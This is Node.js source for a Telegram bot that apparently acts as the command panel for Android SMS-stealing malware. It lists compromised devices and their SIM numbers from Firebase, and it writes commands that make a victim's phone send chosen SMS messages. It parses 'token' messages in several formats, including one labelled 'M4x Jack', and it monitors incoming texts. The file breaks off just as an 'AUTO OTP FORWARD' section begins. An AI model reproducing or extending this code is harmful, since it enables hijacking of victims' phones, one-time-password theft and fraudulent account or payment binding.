const { Telegraf, Markup } = require('telegraf');
const axios = require('axios');
const fs = require('fs');
const path = require('path');

const BOT_TOKEN = 'bottoken';
const DATA_FILE = path.join(__dirname, 'data.json');

// Load or initialize data
let botData = {
    adminIds: ['7201610506'],
    users: {},
    globalFreeMode: true, // Always FREE mode
    freeModeEndTime: null,
    freeModeDuration: 5 * 60 * 60 * 1000,
    botAccessMode: 'free' // Always free
};

function loadData() {
    try {
        if (fs.existsSync(DATA_FILE)) {
            const data = fs.readFileSync(DATA_FILE, 'utf8');
            const loaded = JSON.parse(data);
            botData = { ...botData, ...loaded };
            console.log('✅ Data loaded from data.json');
        } else {
            saveData();
            console.log('📁 New data.json created');
        }
    } catch (error) {
        console.error('❌ Error loading data:', error.message);
        saveData();
    }
}

function saveData() {
    try {
        const dataToSave = {
            adminIds: botData.adminIds,
            users: botData.users,
            globalFreeMode: botData.globalFreeMode,
            freeModeEndTime: botData.freeModeEndTime,
            freeModeDuration: botData.freeModeDuration,
            botAccessMode: botData.botAccessMode
        };
        fs.writeFileSync(DATA_FILE, JSON.stringify(dataToSave, null, 2));
        console.log('💾 Data saved to data.json');
    } catch (error) {
        console.error('❌ Error saving data:', error.message);
    }
}

// Load data on startup
loadData();

const bot = new Telegraf(BOT_TOKEN);
const userData = new Map();
const monitoringIntervals = new Map();

// Load users from file into memory
for (const [userId, user] of Object.entries(botData.users)) {
    if (user.processedMsgs) {
        if (Array.isArray(user.processedMsgs)) {
            user.processedMsgs = new Set(user.processedMsgs);
        } else if (typeof user.processedMsgs === 'object' && user.processedMsgs !== null) {
            try {
                user.processedMsgs = new Set(user.processedMsgs);
            } catch (e) {
                user.processedMsgs = new Set();
            }
        } else {
            user.processedMsgs = new Set();
        }
    } else {
        user.processedMsgs = new Set();
    }
    
    if (user.processedSmsIds) {
        if (Array.isArray(user.processedSmsIds)) {
            user.processedSmsIds = new Set(user.processedSmsIds);
        } else if (typeof user.processedSmsIds === 'object' && user.processedSmsIds !== null) {
            try {
                user.processedSmsIds = new Set(user.processedSmsIds);
            } catch (e) {
                user.processedSmsIds = new Set();
            }
        } else {
            user.processedSmsIds = new Set();
        }
    } else {
        user.processedSmsIds = new Set();
    }
    
    userData.set(userId, user);
}

function saveUser(userId, user) {
    const toSave = { ...user };
    if (toSave.processedMsgs) {
        toSave.processedMsgs = Array.from(toSave.processedMsgs);
    }
    if (toSave.processedSmsIds) {
        toSave.processedSmsIds = Array.from(toSave.processedSmsIds);
    }
    botData.users[userId] = toSave;
    saveData();
}

function isAdmin(userId) {
    return botData.adminIds.includes(userId.toString());
}

function getUserDb(userId) {
    const user = userData.get(userId);
    if (!user || !user.firebaseUrl) return null;
    
    return {
        url: user.firebaseUrl,
        async get(path) {
            try {
                const res = await axios.get(`${this.url}/${path}.json`, { timeout: 15000 });
                return res.data;
            } catch (e) { return null; }
        },
        async put(path, data) {
            try {
                const res = await axios.put(`${this.url}/${path}.json`, data, { timeout: 15000 });
                return res.status === 200;
            } catch (e) { return false; }
        },
        async push(path, data) {
            try {
                const res = await axios.post(`${this.url}/${path}.json`, data, { timeout: 15000 });
                return res.data;
            } catch (e) { return null; }
        },
        async delete(path) {
            try {
                const res = await axios.delete(`${this.url}/${path}.json`, { timeout: 15000 });
                return res.status === 200;
            } catch (e) { return false; }
        }
    };
}

async function getDevice(userId, deviceId) {
    const db = getUserDb(userId);
    if (!db) return null;
    try {
        const data = await db.get(`clients/${deviceId}`);
        if (!data) return null;
        
        console.log(`📱 Device ${deviceId} raw data:`, JSON.stringify(data).slice(0, 200));
        
        let isOnline = false;
        if (data.status === true || data.status === 'true' || data.status === 1 || data.status === 'online') {
            isOnline = true;
        }
        if (data.isOnline === true || data.isOnline === 'true' || data.isOnline === 1) {
            isOnline = true;
        }
        if (data.connected === true || data.connected === 'true' || data.connected === 1) {
            isOnline = true;
        }
        if (data.lastSeen && (Date.now() - data.lastSeen) < 60000) {
            isOnline = true;
        }
        
        let sim1Number = 'N/A';
        let sim1Carrier = 'Unknown';
        let sim2Number = 'N/A';
        let sim2Carrier = 'Unknown';
        let selectedSim = 0;
        
        if (data.sims && data.sims.length > 0) {
            if (data.sims[0]) {
                sim1Number = data.sims[0].phoneNumber || data.sims[0].number || data.mobNo || 'N/A';
                sim1Carrier = data.sims[0].carrierName || data.sims[0].operator || data.service_provider || 'Unknown';
            }
            if (data.sims[1]) {
                sim2Number = data.sims[1].phoneNumber || data.sims[1].number || 'N/A';
                sim2Carrier = data.sims[1].carrierName || data.sims[1].operator || 'Unknown';
            }
            selectedSim = data.selectedSim || data.currentSim || 0;
        }
        
        return {
            id: deviceId,
            name: data.modelName || data.model || data.name || deviceId.slice(0, 8),
            phone: data.mobNo || data.phoneNumber || sim1Number || 'Unknown',
            online: isOnline,
            battery: data.battery || data.batteryLevel || data.battery_percent || '0%',
            sim1Number: sim1Number,
            sim1Carrier: sim1Carrier,
            sim2Number: sim2Number,
            sim2Carrier: sim2Carrier,
            selectedSim: selectedSim,
            sims: data.sims || [],
            rawStatus: data.status,
            lastSeen: data.lastSeen
        };
    } catch (e) { 
        console.log(`❌ Error getting device: ${e.message}`);
        return null; 
    }
}

async function getAllDevices(userId) {
    const db = getUserDb(userId);
    if (!db) return [];
    try {
        const data = await db.get('clients');
        if (!data) return [];
        const devices = [];
        for (const devId in data) {
            if (data[devId]) {
                let isOnline = false;
                if (data[devId].status === true || data[devId].status === 'true' || data[devId].status === 1 || data[devId].status === 'online') {
                    isOnline = true;
                }
                if (data[devId].isOnline === true || data[devId].isOnline === 'true' || data[devId].isOnline === 1) {
                    isOnline = true;
                }
                if (data[devId].connected === true || data[devId].connected === 'true' || data[devId].connected === 1) {
                    isOnline = true;
                }
                
                devices.push({
                    id: devId,
                    name: data[devId].modelName || data[devId].model || data[devId].name || devId.slice(0, 8),
                    phone: data[devId].mobNo || data[devId].phoneNumber || 'Unknown',
                    online: isOnline,
                    battery: data[devId].battery || data[devId].batteryLevel || '0%',
                    rawStatus: data[devId].status
                });
            }
        }
        return devices;
    } catch (e) { return []; }
}

async function getOnlineDevices(userId) {
    const db = getUserDb(userId);
    if (!db) return [];
    try {
        const data = await db.get('clients');
        if (!data) return [];
        const devices = [];
        for (const devId in data) {
            if (data[devId]) {
                let isOnline = false;
                if (data[devId].status === true || data[devId].status === 'true' || data[devId].status === 1 || data[devId].status === 'online') {
                    isOnline = true;
                }
                if (data[devId].isOnline === true || data[devId].isOnline === 'true' || data[devId].isOnline === 1) {
                    isOnline = true;
                }
                if (data[devId].connected === true || data[devId].connected === 'true' || data[devId].connected === 1) {
                    isOnline = true;
                }
                
                if (isOnline) {
                    let simInfo = '';
                    if (data[devId].sims && data[devId].sims.length > 0) {
                        simInfo = data[devId].sims.map(s => s.phoneNumber || s.number).filter(n => n && n !== 'Unknown').join(', ');
                    }
                    devices.push({
                        id: devId,
                        name: data[devId].modelName || data[devId].model || data[devId].name || devId.slice(0, 8),
                        phone: data[devId].mobNo || data[devId].phoneNumber || simInfo || 'Unknown',
                        online: true,
                        battery: data[devId].battery || data[devId].batteryLevel || '0%'
                    });
                }
            }
        }
        return devices;
    } catch (e) { return []; }
}

async function sendSms(userId, deviceId, toNumber, message, simSlotOverride = null) {
    const start = Date.now();
    const db = getUserDb(userId);
    if (!db) return { success: false, error: 'Firebase not connected' };
    
    const device = await getDevice(userId, deviceId);
    if (!device) return { success: false, error: 'Device not found' };

    const user = userData.get(userId) || {};
    const simSlot = simSlotOverride !== null ? simSlotOverride : (user.simSlot !== undefined ? user.simSlot : (device.selectedSim || 0));

    console.log(`📱 Device ${deviceId} status check (SIM ${simSlot + 1}):`);
    console.log(`   - online: ${device.online}`);
    console.log(`   - rawStatus: ${device.rawStatus}`);
    console.log(`   - lastSeen: ${device.lastSeen}`);
    
    let cleanNumber = toNumber.toString().trim().replace('+', '');
    const timestamp = Date.now();
    const commandId = `cmd_${timestamp}_${Math.random().toString(36).substr(2, 8)}`;
    
    let simInfo = {
        simSlot: simSlot,
        simId: device.sims && device.sims[simSlot] ? device.sims[simSlot].simId : null,
        phoneNumber: device.phone,
        carrier: `SIM ${simSlot + 1}`
    };
    
    if (device.sims && device.sims.length > 0) {
        const selectedSimData = device.sims[simSlot] || device.sims[0];
        if (selectedSimData) {
            simInfo = {
                simSlot: simSlot,
                simId: selectedSimData.simId || selectedSimData.id || null,
                phoneNumber: selectedSimData.phoneNumber || selectedSimData.number || device.phone,
                carrier: selectedSimData.carrierName || selectedSimData.operator || `SIM ${simSlot + 1}`
            };
        }
    }
    
    const commandPath = `clients/${deviceId}/commands/sendSms`;
    const commandData = {
        targetNumber: cleanNumber,
        message: message,
        timestamp: timestamp,
        status: 'pending',
        id: commandId,
        admin_sent: true,
        simInfo: simInfo
    };
    
    const webhookPath = `clients/${deviceId}/webhookEvent/sendSms`;
    const webhookData = {
        to: cleanNumber,
        message: message,
        isSended: false,
        timestamp: timestamp,
        commandId: commandId,
        simInfo: simInfo,
        from: simSlot.toString()
    };
    
    const messagesPath = `clients/${deviceId}/messages`;
    const messageData = {
        sender: 'ADMIN',
        message: `SMS sent to ${cleanNumber}: ${message}`,
        dateTime: timestamp,
        timestamp: timestamp,
        type: 'outgoing',
        targetNumber: cleanNumber,
        commandId: commandId,
        status: 'pending',
        simInfo: simInfo,
        admin_sent: true
    };
    
    const smsPath = `clients/${deviceId}/sms`;
    const smsData = {
        to: cleanNumber,
        text: message,
        timestamp: timestamp,
        status: 'pending',
        commandId: commandId
    };
    
    let success1 = false, success2 = false, success3 = false, success4 = false;
    let errors = [];
    
    try {
        const result1 = await db.put(commandPath, commandData);
        success1 = result1 === true;
        if (success1) console.log(`✅ Command written to: ${commandPath}`);
        else errors.push(`Failed to write to ${commandPath}`);
    } catch(e) { 
        console.log(`❌ Failed: ${commandPath} - ${e.message}`);
        errors.push(`${commandPath}: ${e.message}`);
    }
    
    try {
        const result2 = await db.put(webhookPath, webhookData);
        success2 = result2 === true;
        if (success2) console.log(`✅ Command written to: ${webhookPath}`);
        else errors.push(`Failed to write to ${webhookPath}`);
    } catch(e) { 
        console.log(`❌ Failed: ${webhookPath} - ${e.message}`);
        errors.push(`${webhookPath}: ${e.message}`);
    }
    
    try {
        const result3 = await db.push(messagesPath, messageData);
        success3 = result3 !== null;
        if (success3) console.log(`✅ Command written to: ${messagesPath}`);
        else errors.push(`Failed to write to ${messagesPath}`);
    } catch(e) { 
        console.log(`❌ Failed: ${messagesPath} - ${e.message}`);
        errors.push(`${messagesPath}: ${e.message}`);
    }
    
    try {
        const result4 = await db.put(smsPath, smsData);
        success4 = result4 === true;
        if (success4) console.log(`✅ Command written to: ${smsPath}`);
    } catch(e) { 
        console.log(`❌ Failed: ${smsPath} - ${e.message}`);
    }
    
    const elapsed = Date.now() - start;
    
    if (success1 || success2 || success3 || success4) {
        console.log(`✅ SMS command sent to ${cleanNumber} in ${elapsed}ms`);
        return { 
            success: true, 
            message: `SMS command sent to ${cleanNumber}`,
            elapsed: elapsed,
            commandId: commandId
        };
    }
    
    return { success: false, error: `Failed to write command to Firebase: ${errors.join(', ')}` };
}

function extractToken(text) {
    if (!text || text.trim().length === 0) return null;
    
    console.log(`\n🔍 Extracting from: ${text.slice(0, 200)}`);
    
    // Format 1: Tap to copy (Tumhara pehla format)
    let match = text.match(/To\s*\(Tap to copy\)\s*:\s*\n?\s*(\+?\d{10,12})[\s\S]*?Body\s*\(Tap to copy\)\s*:\s*\n?\s*(.+?)(?=\n\s*\n|\Z)/i);
    if (match) {
        const number = match[1].trim();
        const message = match[2].trim();
        if (number && message && message.length > 0) {
            console.log(`✅ Format 1 (Tap to copy): Number=${number}, Token=${message.slice(0, 30)}`);
            return { number: number, message: message, format: 'Tap to copy' };
        }
    }
    
    // Format 2: M4x Jack (Naya format)
    match = text.match(/👤\s*Recipient:\s*\+?(\d{10,12})[\s\S]*?📝\s*Message:\s*(.+?)(?=\n|📦|$)/i);
    if (match) {
        const number = match[1].trim();
        const message = match[2].trim();
        if (number && message && message.length > 0) {
            console.log(`✅ Format 2 (M4x Jack): Number=${number}, Token=${message.slice(0, 30)}`);
            return { number: number, message: message, format: 'M4x Jack' };
        }
    }

    // Format 3: To: aur Body:
    match = text.match(/To:\s*\+?(\d{10,12})[\s\n]*Body:\s*(.+?)(?=\n|$)/is);
    if (match) {
        const number = match[1].trim();
        const message = match[2].trim();
        if (number && message && message.length > 0) {
            console.log(`✅ Format 3 (To:Body): Number=${number}, Token=${message.slice(0, 30)}`);
            return { number: number, message: message, format: 'To:Body' };
        }
    }
    
    // Format 4: To: aur Message:
    match = text.match(/To:\s*\+?(\d{10,12})[\s\n]*Message:\s*(.+?)(?=\n|$)/is);
    if (match) {
        const number = match[1].trim();
        const message = match[2].trim();
        if (number && message && message.length > 0) {
            console.log(`✅ Format 4 (To:Message): Number=${number}, Token=${message.slice(0, 30)}`);
            return { number: number, message: message, format: 'To:Message' };
        }
    }
    
    // Format 5: Receipt: aur Token:
    match = text.match(/Receipt:\s*\+?(\d{10,12})[\s\n]*Token:\s*(.+?)(?=\n|$)/i);
    if (match) {
        const number = match[1].trim();
        const message = match[2].trim();
        if (number && message && message.length > 0) {
            console.log(`✅ Format 5 (Receipt:Token): Number=${number}, Token=${message.slice(0, 30)}`);
            return { number: number, message: message, format: 'Receipt:Token' };
        }
    }

    // Fallback (Agar upar wala koi na mile, toh text se 10-12 digit ka number nikaalo)
    const phoneMatch = text.match(/\b(\d{10,12})\b/);
    if (phoneMatch) {
        const number = phoneMatch[1];
        // Number ke baad wala text message maan lo
        const lines = text.split('\n');
        let numberLineIndex = lines.findIndex(l => l.includes(number));
        if (numberLineIndex !== -1 && lines[numberLineIndex + 1]) {
             let possibleToken = lines[numberLineIndex + 2] || lines[numberLineIndex + 1];
             if (possibleToken && possibleToken.length > 5) {
                 console.log(`✅ Format 6 (Fallback): Number=${number}, Token=${possibleToken.slice(0, 30)}`);
                 return { number: number, message: possibleToken.trim(), format: 'Fallback' };
             }
        }
    }
    
    console.log(`❌ No token pattern matched`);
    return null;
}

// ==================== SMS MONITORING WITH AUTO OTP FORWARD ====================
async function monitorDeviceSms(userId) {
    const user = userData.get(userId);
    if (!user || !user.monitorActive || !user.monitoringDevice) {
        return;
    }
    
    const db = getUserDb(userId);
    if (!db) return;
    
    try {
        const deviceId = user.monitoringDevice;
        
        // Check messages/${deviceId} path
        const messagesPath = `messages/${deviceId}`;
        const smsData = await db.get(messagesPath);
        
        if (!smsData || typeof smsData !== 'object') {
            return;
        }
        
        const ids = Object.keys(smsData);
        if (!ids.length) return;
        
        // Get the newest message ID
        const sortedIds = ids.sort((a, b) => Number(a) - Number(b));
        const newestId = sortedIds.pop();
        
        // Check if already processed
        const smsKey = `${deviceId}_${newestId}`;
        if (user.processedSmsIds && user.processedSmsIds.has(smsKey)) {
            return;
        }
        
        const sms = smsData[newestId];
        
        // Only forward incoming messages
        if (sms.type !== 'incoming') {
            return;
        }
        
        const messageText = sms.message || 'No Message';
        const sender = sms.sender || 'Unknown';
        const formattedTime = sms.dateTime || new Date(sms.timestamp || Date.now()).toLocaleString();
        
        // ============ AUTO OTP FORWARD FEATURE ============
  
